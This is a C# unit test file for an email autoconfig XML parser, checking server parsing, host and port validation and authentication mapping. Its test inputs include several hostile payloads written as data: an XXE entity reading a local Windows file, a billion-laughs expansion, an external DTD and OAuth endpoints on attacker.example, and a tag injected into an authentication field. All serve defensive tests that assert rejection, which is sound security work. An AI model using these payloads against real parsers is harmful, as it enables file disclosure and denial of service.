using MailMonitor.Core.Accounts;
using MailMonitor.Core.AccountSetup;
using MailMonitor.Infrastructure.AccountDiscovery;
using static MailMonitor.Infrastructure.Tests.AccountDiscovery.AutoconfigXml;

namespace MailMonitor.Infrastructure.Tests.AccountDiscovery;

public sealed class AutoconfigXmlParserTests
{
    [Fact]
    public void Parses_imap_and_pop3_entries()
    {
        var xml = Document(
            Server("imap", "imap.example.com", 993, "SSL", user: "%EMAILLOCALPART%"),
            Server("pop3", "pop.example.com", 110, "STARTTLS"));

        var result = AutoconfigXmlParser.Parse(xml, "example.com");

        Assert.True(result.IsValidDocument);
        Assert.Empty(result.Warnings);
        Assert.Collection(result.Servers,
            s =>
            {
                Assert.Equal(MailProtocol.Imap, s.Protocol);
                Assert.Equal("imap.example.com", s.Host);
                Assert.Equal(993, s.Port);
                Assert.Equal(TransportSecurity.ImplicitTls, s.Security);
                Assert.Equal(AutoconfigAuth.Password, s.Authentication);
                Assert.Equal("%EMAILLOCALPART%", s.UserNameTemplate);
            },
            s =>
            {
                Assert.Equal(MailProtocol.Pop3, s.Protocol);
                Assert.Equal(TransportSecurity.StartTlsRequired, s.Security);
            });
    }

    [Fact]
    public void Plain_socket_entries_are_dropped_with_a_warning()
    {
        var xml = Document(Server("imap", "imap.example.com", 143, "plain"), Server("imap", "imap.example.com", 993, "SSL"));

        var result = AutoconfigXmlParser.Parse(xml, "example.com");

        var server = Assert.Single(result.Servers);
        Assert.Equal(993, server.Port);
        Assert.Contains(DiscoveryStepDetails.PlainSocketDropped, result.Warnings);
    }

    [Theory]
    [InlineData("""<?xml version="1.0"?><!DOCTYPE clientConfig [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><clientConfig><emailProvider><incomingServer type="imap"><hostname>&xxe;</hostname></incomingServer></emailProvider></clientConfig>""")]
    [InlineData("""<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;">]><clientConfig><emailProvider>&lol2;</emailProvider></clientConfig>""")]
    [InlineData("""<?xml version="1.0"?><!doctype clientConfig SYSTEM "https://attacker.example/x.dtd"><clientConfig/>""")]
    public void Dtd_and_external_entities_are_rejected(string xml)
    {
        var result = AutoconfigXmlParser.Parse(xml, "example.com");
        Assert.False(result.IsValidDocument);
        Assert.Equal([DiscoveryStepDetails.DtdProhibited], result.Warnings);
    }

    [Fact]
    public void Oversized_documents_are_rejected()
    {
        var padding = new string(' ', AutoconfigXmlParser.MaxDocumentCharacters);
        var xml = Document(Server("imap", "imap.example.com", 993, "SSL")).Replace("<domain>", "<domain>" + padding, StringComparison.Ordinal);
        var result = AutoconfigXmlParser.Parse(xml, "example.com");
        Assert.False(result.IsValidDocument);
    }

    [Theory]
    [InlineData("<clientConfig><emailProvider><incomingServer type=\"imap\">")]
    [InlineData("<html><body>not autoconfig</body></html>")]
    [InlineData("<clientConfig version=\"1.1\"></clientConfig>")]
    [InlineData("")]
    public void Malformed_or_foreign_documents_are_invalid(string xml)
    {
        var result = AutoconfigXmlParser.Parse(xml, "example.com");
        Assert.False(result.IsValidDocument);
        Assert.Empty(result.Servers);
    }

    [Theory]
    [InlineData("192.0.2.1", 993)]
    [InlineData("[2001:db8::1]", 993)]
    [InlineData("user@imap.example.com", 993)]
    [InlineData("imap.example.com", 0)]
    [InlineData("imap.example.com", 70000)]
    [InlineData("localhost", 993)]
    public void Invalid_hosts_and_ports_are_dropped(string host, int port)
    {
        var result = AutoconfigXmlParser.Parse(Document(Server("imap", host, port, "SSL")), "example.com");
        Assert.True(result.IsValidDocument);
        Assert.Empty(result.Servers);
        Assert.Contains(DiscoveryStepDetails.InvalidServerDropped, result.Warnings);
    }

    [Fact]
    public void Authentication_mapping_ignores_unsupported_methods_and_oauth_metadata()
    {
        var xml = Document(
            Server("imap", "imap.example.com", 993, "SSL", auth: "OAuth2</authentication><authentication>password-encrypted"),
            Server("pop3", "pop.example.com", 995, "SSL", auth: "NTLM"),
            """<oAuth2><issuer>attacker.example</issuer><scope>all</scope><authURL>https://attacker.example/a</authURL><tokenURL>https://attacker.example/t</tokenURL></oAuth2>""");

        var result = AutoconfigXmlParser.Parse(xml, "example.com");

        var server = Assert.Single(result.Servers);
        Assert.Equal(AutoconfigAuth.OAuth2, server.Authentication);
        Assert.Contains(DiscoveryStepDetails.UnsupportedAuthenticationDropped, result.Warnings);
        Assert.Contains(DiscoveryStepDetails.DiscoveredOAuthIgnored, result.Warnings);
    }

    [Fact]
    public void Email_domain_placeholder_in_host_is_resolved_and_validated()
    {
        var result = AutoconfigXmlParser.Parse(Document(Server("imap", "imap.%EMAILDOMAIN%", 993, "SSL")), "example.com");
        Assert.Equal("imap.example.com", Assert.Single(result.Servers).Host);
    }

    [Fact]
    public void Unsupported_server_types_are_skipped_silently()
    {
        var xml = Document(Server("exchange", "mail.example.com", 443, "SSL"), Server("imap", "imap.example.com", 993, "SSL"));
        var result = AutoconfigXmlParser.Parse(xml, "example.com");
        Assert.Single(result.Servers);
        Assert.Empty(result.Warnings);
    }
}
